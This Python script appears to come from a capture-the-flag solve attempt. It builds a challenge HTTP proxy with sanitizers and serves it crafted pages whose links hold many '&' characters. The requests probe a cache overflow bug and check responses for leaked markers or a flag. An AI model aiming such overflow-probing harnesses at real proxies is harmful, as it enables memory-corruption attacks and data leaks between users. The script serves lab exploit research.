#!/usr/bin/env python3
from __future__ import annotations

import os
import re
import socket
import subprocess
import threading
import time
from pathlib import Path


ROOT = Path("/work")
SRC = ROOT / "solve" / "attempt-codex-02" / "src"
ATT = ROOT / "solve" / "attempt-codex-03"
BUILD = ATT / "cache-asan-build"
OUT = ATT / "cache_overflow_outputs"
LOG = ATT / "cache_overflow_primitive.log"
PROXY = BUILD / "P1gROXY"


def build_proxy() -> str:
    BUILD.mkdir(parents=True, exist_ok=True)
    cfg = subprocess.run([
        "cmake", "-S", str(SRC / "services/proxy"), "-B", str(BUILD),
        "-DCMAKE_BUILD_TYPE=Debug",
        "-DCMAKE_CXX_FLAGS=-fsanitize=address,undefined -fno-omit-frame-pointer",
        "-DCMAKE_EXE_LINKER_FLAGS=-fsanitize=address,undefined",
    ], text=True, capture_output=True)
    bld = subprocess.run(["cmake", "--build", str(BUILD), "--parallel", "2"], text=True, capture_output=True)
    return f"configure rc={cfg.returncode}\n{cfg.stdout}{cfg.stderr}\nbuild rc={bld.returncode}\n{bld.stdout}{bld.stderr}\n"


def http_response(body: bytes, status: bytes = b"HTTP/1.1 200 OK", ctype: bytes = b"text/html") -> bytes:
    return (
        status + b"\r\n"
        + b"Content-Type: " + ctype + b"\r\n"
        + b"Cache-Control: public, max-age=60\r\n"
        + b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n"
        + body
    )


class FakeBackend(threading.Thread):
    def __init__(self, port: int, amp_count: int):
        super().__init__(daemon=True)
        self.port = port
        self.amp_count = amp_count
        self.seen: list[str] = []
        self.stop = False

    def body_for(self, path: str) -> bytes:
        if path.startswith("/victim"):
            return b"<html><title>victim</title><p>VICTIM_MARKER_7df85ad2</p></html>"
        if path.startswith("/probe"):
            pad = b"P" * 64
            return b"<html><title>probe</title><p>PROBE_MARKER_b64b2b</p>" + pad + b"</html>"
        if path.startswith("/overflow"):
            amps = b"&" * self.amp_count
            href = f"http://127.0.0.1:{self.port}/".encode() + amps + b"/CACHE_OVERFLOW_MARKER"
            return b"<html><a href=\"" + href + b"\">boom</a><p>TAIL_MARKER_8d8d9a</p></html>"
        return b"<html><p>ROOT_MARKER</p></html>"

    def run(self) -> None:
        with socket.socket() as s:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("127.0.0.1", self.port))
            s.listen(32)
            s.settimeout(0.2)
            while not self.stop:
                try:
                    conn, _ = s.accept()
                except socket.timeout:
                    continue
                with conn:
                    data = conn.recv(8192)
                    first = data.split(b"\r\n", 1)[0].decode("latin1", "replace")
                    m = re.match(r"[A-Z]+ ([^ ]+)", first)
                    path = m.group(1) if m else "/"
                    self.seen.append(path)
                    conn.sendall(http_response(self.body_for(path)))


def fetch(port: int, path: str, accept: str = "text/html") -> bytes:
    req = (
        f"GET {path} HTTP/1.1\r\n"
        "Host: edge.local\r\n"
        f"Accept: {accept}\r\n"
        "Connection: close\r\n\r\n"
    ).encode()
    out = bytearray()
    with socket.create_connection(("127.0.0.1", port), timeout=2) as s:
        s.settimeout(2)
        s.sendall(req)
        while True:
            try:
                chunk = s.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            out += chunk
    return bytes(out)


def run_case(amp_count: int) -> str:
    backend_port = 21081 + amp_count
    proxy_port = 22080 + amp_count
    backend = FakeBackend(backend_port, amp_count)
    backend.start()
    env = os.environ.copy()
    env.update({
        "P1GROXY_LISTEN_HOST": "127.0.0.1",
        "P1GROXY_LISTEN_PORT": str(proxy_port),
        "P1GROXY_UPSTREAM_HOST": "127.0.0.1",
        "P1GROXY_UPSTREAM_PORT": str(backend_port),
        "P1GROXY_SOCKET_TIMEOUT_SECONDS": "2",
        "ASAN_OPTIONS": "abort_on_error=1:detect_leaks=0:symbolize=1",
    })
    proc = subprocess.Popen([str(PROXY)], cwd=ATT, env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    time.sleep(0.3)
    saved: dict[str, bytes] = {}
    try:
        sequence = [
            ("victim_fill", "/victim"),
            ("probe_fill", "/probe"),
            ("overflow_first", "/overflow"),
            ("victim_cached", "/victim"),
            ("probe_cached", "/probe"),
            ("overflow_cached", "/overflow"),
        ]
        for label, path in sequence:
            try:
                saved[label] = fetch(proxy_port, path)
            except Exception as e:
                saved[label] = f"CLIENT_ERROR {type(e).__name__}: {e}".encode()
            time.sleep(0.05)
        time.sleep(0.2)
    finally:
        backend.stop = True
        rc = proc.poll()
        if rc is None:
            proc.terminate()
            try:
                proc.wait(timeout=1)
            except subprocess.TimeoutExpired:
                proc.kill()
        log = proc.stdout.read() if proc.stdout else b""
    case_dir = OUT / f"amps_{amp_count:02d}"
    case_dir.mkdir(parents=True, exist_ok=True)
    for label, data in saved.items():
        (case_dir / f"{label}.bin").write_bytes(data)
    (case_dir / "proxy.log").write_bytes(log)
    (case_dir / "backend_seen.txt").write_text("\n".join(backend.seen) + "\n")
    status = {k: v.split(b"\r\n", 1)[0].decode("latin1", "replace") for k, v in saved.items()}
    markers = {k: sorted(set(re.findall(rb"(?:VICTIM|PROBE|TAIL|CACHE_OVERFLOW)_MARKER[_A-Za-z0-9]*", v))) for k, v in saved.items()}
    asan = b"ERROR: AddressSanitizer" in log or b"runtime error:" in log
    flaggy = any(b"R3CTF{" in v or b"r3ctf{" in v for v in saved.values()) or b"R3CTF{" in log
    return f"amps={amp_count} rc={rc} asan={asan} flaggy={flaggy} seen={backend.seen!r} status={status!r} markers={markers!r} log_bytes={len(log)}"


def main() -> int:
    OUT.mkdir(parents=True, exist_ok=True)
    lines = [build_proxy()]
    for amp_count in range(1, 9):
        lines.append(run_case(amp_count))
    LOG.write_text("\n".join(lines) + "\n")
    print(LOG.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
